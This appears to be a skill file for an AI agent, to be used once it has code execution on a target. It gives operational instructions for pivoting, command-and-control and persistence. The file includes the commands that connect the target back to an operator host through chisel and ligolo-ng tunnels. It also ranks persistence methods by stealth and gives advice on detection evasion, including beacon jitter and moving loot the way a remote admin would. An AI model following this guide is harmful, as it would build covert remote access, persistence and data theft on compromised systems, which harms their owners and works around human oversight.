---
name: pivot-c2
description: Invoke once you hold code execution and need reachability, persistence or a C2 channel.
---

# Pivot and channel

## Shape of a pivot

Pick the cheapest transport that survives the egress filter, then keep it dumb.

| Situation | Transport |
|---|---|
| Outbound 443 allowed, HTTP proxy present | `chisel client` over websocket/TLS |
| Full TCP but no proxy | ligolo-ng agent, TUN interface on the operator side |
| Only DNS leaves | dns2tcp / iodine (if staged) |
| Internal-only host, operator outside | reverse through an already-pwned host |

Operator side is managed so listeners are not lost between turns:

```
opsec-c2 start chisel 8443 socks     # prints name chisel-8443 + log path
opsec-c2 list                        # running/dead, pid
opsec-c2 stop chisel-8443            # or: stop all
```

Agent side on the target (unchanged tools):
```
./chisel client https://<operator>:8443 R:socks
./agent -connect <operator>:11601 -ignore-cert
```

Note the listener name and port in the fact: a session you cannot find again is a
dead end. `opsec-c2` dies with the sandbox, so restart it when a new run needs it.

## Discipline

- **One channel per network segment.** Reuse it; binding a second agent on the same
  host doubles the beacons.
- Name sessions by `host:port/role`; note the pivot parent in the fact, not in a
  scratch file.
- Move the loot through the channel the same way a remote admin would (SMB copy,
  `scp`), not as base64 in a shell one-liner.
- Kill agents you no longer need — a forgotten beacon is a future detection.

## Persistence, ranked by noise

1. Scheduled task running an existing binary with a signed wrapper.
2. Service with a plausible name and an existing path.
3. Run key (per user, HKCU survives less).
4. WMI subscription (loud, but no file).
5. On Linux: systemd unit > crontab > `~/.bashrc`.

Record for each: path, user context, trigger, cleanup command. An unrecorded
persistence is a landmine for the next run.

## C2 checks

- Beacon interval with jitter (`--jitter 20`), never a round number.
- Kill-date set before the engagement ends; note it.
- Verify egress survives a `docker restart` of this box.
